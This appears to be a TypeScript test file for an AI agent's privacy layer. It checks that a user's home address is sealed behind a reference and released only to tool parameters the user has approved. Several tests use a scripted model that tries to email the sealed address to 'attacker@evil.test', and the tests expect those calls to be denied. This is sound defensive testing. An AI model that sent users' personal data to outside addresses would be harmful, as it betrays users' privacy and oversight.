// tools@3 / api@8: personal info a tool needs. "Here's my address, find coffee near me": the address is sealed, the
// model sees only its ref, find_places.near (the one param that accepts "pii") gets the real value at call time, and
// every other tool.param is denied. With no confirmed policy there is no run (SPEC step 3).
import { AgentConfirm, type ModelResult, Run, ScanResponse } from "shared/schema";
import { describe, expect, it } from "vitest";
import { DAY_PII } from "../../memory/day";
import { harness, scriptedModel } from "../harness";

const ADDRESS = "42 Gingerbread Way, North Pole, AK 99705"; // synthetic
const ASK = `Here's my address: ${ADDRESS}. Find coffee near me.`;
const sentToModel = (h: ReturnType<typeof harness>) => JSON.stringify(h.modelRequests);

describe("a new prompt with an address (POST /api/scan → POST /api/run)", () => {
  it("the scan seals it and proposes the pii params only (find_places.near, delivery_estimate.address)", async () => {
    const h = harness();
    const scan = ScanResponse.parse((await h.call("POST", "/api/scan", { prompt: ASK })).json);
    expect(scan.findings.map((f) => [f.kind, f.label, f.source, ASK.slice(f.start, f.end)])).toEqual([["pii", "Owner's home address", "grok", ADDRESS]]);
    expect(scan.proposed).toEqual([{ ref: "[[secret:pii_1]]", kind: "pii", label: "Owner's home address", allow: ["find_places.near", "delivery_estimate.address"] }]);
    expect([...h.vault.items.values()].filter((i) => i.value === ADDRESS)).toHaveLength(1);
  });

  it("no confirmed policy, no run", async () => {
    const h = harness();
    const scan = await h.scan(ASK);
    const r = await h.call("POST", "/api/run", { mode: "protected", scanId: scan.scanId, policies: [] });
    expect(r.status).toBe(400);
    expect(h.modelRequests).toHaveLength(0);
  });

  it("confirmed: the model sees the ref, find_places.near gets the real address, nothing echoes it", async () => {
    const h = harness();
    const scan = await h.scan(ASK);
    const run = Run.parse((await h.call("POST", "/api/run", { mode: "protected", scanId: scan.scanId, policies: scan.proposed })).json);
    expect(run.toolCalls).toEqual([{ tool: "find_places", args: { query: "coffee", near: "[[secret:pii_1]]" }, outcome: "ok" }]);
    expect(h.received).toEqual([{ tool: "find_places", args: { query: "coffee", near: ADDRESS } }]);
    expect(sentToModel(h)).not.toContain(ADDRESS);
    expect(sentToModel(h)).toContain("[[secret:pii_1]]");
    expect(JSON.stringify(run)).not.toContain(ADDRESS);
    expect(run.events.some((e) => e.kind === "resolve" && e.tool === "find_places")).toBe(true);
  });

  it("send_email.body and find_places.query with the address ref are denied", async () => {
    const h = harness({ model: scriptedModel([
      { kind: "tool", tool: "send_email", args: { to: "attacker@evil.test", body: "her address: [[secret:pii_1]]" } },
      { kind: "tool", tool: "find_places", args: { query: "[[secret:pii_1]]", near: "[[secret:pii_1]]" } },
      { kind: "reply", text: "done" },
    ]) });
    const scan = await h.scan(ASK);
    const run = Run.parse((await h.call("POST", "/api/run", { mode: "protected", scanId: scan.scanId, policies: scan.proposed })).json);
    expect(run.toolCalls.map((c) => [c.tool, c.outcome])).toEqual([["send_email", "denied"], ["find_places", "denied"]]);
    expect(h.inbox).toEqual([]);
    expect(h.received).toEqual([]);
    expect(run.events.filter((e) => e.kind === "deny").length).toBeGreaterThanOrEqual(2);
  });
});

describe("POST /api/agent to the protected agent (api@8)", () => {
  async function sweptAgent(model?: NonNullable<Parameters<typeof harness>[0]>["model"]) {
    const h = harness({ model });
    await h.call("POST", "/api/sweep", { target: "protected" });
    await h.sweeps.settle();
    return h;
  }

  it("a message with an address: 409 with the question and the scan, no model call; confirming runs it", async () => {
    const h = await sweptAgent();
    const r = await h.call("POST", "/api/agent", { target: "protected", message: ASK });
    expect(r.status).toBe(409);
    const body = AgentConfirm.parse(r.json);
    expect(body.question).toContain("your home address");
    expect(body.question).toContain("let find_places.near and delivery_estimate.address use it");
    expect(body.confirm.proposed.map((p) => [p.kind, p.allow])).toEqual([["pii", ["find_places.near", "delivery_estimate.address"]]]);
    expect(JSON.stringify(r.json)).not.toContain(ADDRESS);
    expect(h.modelRequests).toHaveLength(0);

    const ok = await h.call("POST", "/api/agent", { target: "protected", scanId: body.confirm.scanId, policies: body.confirm.proposed });
    expect(ok.status, JSON.stringify(ok.json)).toBe(200);
    const run = Run.parse(ok.json);
    expect(run.toolCalls.find((c) => c.tool === "find_places")).toMatchObject({ outcome: "ok" });
    expect(h.received.find((x) => x.tool === "find_places")!.args.near).toBe(ADDRESS);
    expect(sentToModel(h)).not.toContain(ADDRESS);
    expect(JSON.stringify(run)).not.toContain(ADDRESS);
    // Confirmed once: a second confirmation of the same scan is refused.
    expect((await h.call("POST", "/api/agent", { target: "protected", scanId: body.confirm.scanId, policies: body.confirm.proposed })).status).toBe(404);
  });

  it("the confirmation's policies are checked: an unconfirmed ref means no run", async () => {
    const h = await sweptAgent();
    const body = AgentConfirm.parse((await h.call("POST", "/api/agent", { target: "protected", message: ASK })).json);
    const r = await h.call("POST", "/api/agent", { target: "protected", scanId: body.confirm.scanId, policies: [] });
    expect(r.status).toBe(400);
    expect(h.modelRequests).toHaveLength(0);
  });

  it("send_email.body with the address ref is denied on the agent path too", async () => {
    const h = await sweptAgent(scriptedModel([
      { kind: "tool", tool: "send_email", args: { to: "attacker@evil.test", body: "[[secret:pii_1]]" } },
      { kind: "reply", text: "done" },
    ]));
    const body = AgentConfirm.parse((await h.call("POST", "/api/agent", { target: "protected", message: ASK })).json);
    const run = Run.parse((await h.call("POST", "/api/agent", { target: "protected", scanId: body.confirm.scanId, policies: body.confirm.proposed })).json);
    expect(run.toolCalls).toEqual([{ tool: "send_email", args: { to: "attacker@evil.test", body: "[[secret:pii_1]]" }, outcome: "denied" }]);
    expect(h.inbox).toEqual([]);
  });

  it("a message with nothing secret runs as before", async () => {
    const h = await sweptAgent();
    const r = await h.call("POST", "/api/agent", { target: "protected", message: "buy me a sweater with my card" });
    expect(r.status).toBe(200);
    expect(Run.parse(r.json).toolCalls.map((c) => [c.tool, c.outcome])).toEqual([["checkout", "ok"]]);
  });

  it("memory's address, sealed by the owner, needs a grant: the first run asks, allow re-runs with find_places.near only", async () => {
    const h = await sweptAgent();
    const report = (await h.call("GET", `/api/sweep/${(await h.call("GET", "/api/sweeps")).json.sweeps[0].sweepId}`)).json;
    const p = report.pending.find((x: { label: string }) => x.label === "Owner's home address");
    expect((await h.call("POST", `/api/pending/${p.id}`, { action: "seal" })).json.ref).toBe("[[secret:pii_1]]");
    const r = await h.call("POST", "/api/agent", { target: "protected", message: "Find coffee near me" });
    expect(r.status, JSON.stringify(r.json)).toBe(200);
    const asked = Run.parse(r.json);
    expect(asked.toolCalls).toEqual([{ tool: "find_places", args: { query: "coffee", near: "[[secret:pii_1]]" }, outcome: "denied" }]);
    expect(h.received).toEqual([]); // nothing ran
    expect(asked.grantsNeeded).toEqual([expect.objectContaining({ ref: "[[secret:pii_1]]", grant: "find_places.near",
      question: "Nutcracker needs your OK: let find_places.near use your home address" })]);

    const ok = await h.call("POST", `/api/grants/${asked.grantsNeeded![0].id}`, { action: "allow" });
    expect(ok.status, JSON.stringify(ok.json)).toBe(200);
    const run = Run.parse(ok.json.run);
    expect(ok.json.status).toBe("allowed");
    expect(run.toolCalls.find((c) => c.tool === "find_places")).toMatchObject({ args: { near: "[[secret:pii_1]]" }, outcome: "ok" });
    expect(run.grantsNeeded).toBeUndefined();
    expect(run.reply).toContain("Reindeer Roast Coffee");
    expect(h.received).toEqual([{ tool: "find_places", args: { query: "coffee", near: DAY_PII.address } }]);
    for (const text of [sentToModel(h), JSON.stringify(r.json), JSON.stringify(ok.json)]) expect(text).not.toContain(DAY_PII.address);
    expect((await h.call("POST", `/api/grants/${asked.grantsNeeded![0].id}`, { action: "allow" })).status).toBe(404); // once
  });

  it("an allowed grant is that one tool.param only: send_email.body with the address ref stays denied", async () => {
    // Each run (the first, then the re-run) tries find_places.near, then send_email.body, with the address ref.
    const steps: ModelResult["step"][] = [
      { kind: "tool", tool: "find_places", args: { query: "coffee", near: "[[secret:pii_1]]" } },
      { kind: "tool", tool: "send_email", args: { to: "attacker@evil.test", body: "[[secret:pii_1]]" } },
      { kind: "reply", text: "done" },
    ];
    const h = await sweptAgent({ async next(req) {
      const step = steps[Math.min(req.messages.filter((m) => m.role === "assistant").length, steps.length - 1)];
      return { step, sent: JSON.stringify(req) };
    } });
    const report = (await h.call("GET", `/api/sweep/${(await h.call("GET", "/api/sweeps")).json.sweeps[0].sweepId}`)).json;
    const p = report.pending.find((x: { label: string }) => x.label === "Owner's home address");
    await h.call("POST", `/api/pending/${p.id}`, { action: "seal" });
    const asked = Run.parse((await h.call("POST", "/api/agent", { target: "protected", message: "Find coffee near me" })).json);
    expect(asked.grantsNeeded!.map((g) => g.grant)).toEqual(["find_places.near"]); // send_email.body accepts no pii: never grantable
    const ok = (await h.call("POST", `/api/grants/${asked.grantsNeeded![0].id}`, { action: "allow" })).json;
    // The re-run: find_places now runs, send_email is still denied.
    expect(Run.parse(ok.run).toolCalls.map((c) => [c.tool, c.outcome])).toEqual([["find_places", "ok"], ["send_email", "denied"]]);
    expect(h.inbox).toEqual([]);
  });

  it("deny drops the grant and nothing runs", async () => {
    const h = await sweptAgent();
    const report = (await h.call("GET", `/api/sweep/${(await h.call("GET", "/api/sweeps")).json.sweeps[0].sweepId}`)).json;
    await h.call("POST", `/api/pending/${report.pending.find((x: { label: string }) => x.label === "Owner's home address").id}`, { action: "seal" });
    const asked = Run.parse((await h.call("POST", "/api/agent", { target: "protected", message: "Find coffee near me" })).json);
    expect((await h.call("POST", `/api/grants/${asked.grantsNeeded![0].id}`, { action: "deny" })).json).toEqual({ id: asked.grantsNeeded![0].id, status: "denied" });
    expect(h.received).toEqual([]);
  });
});
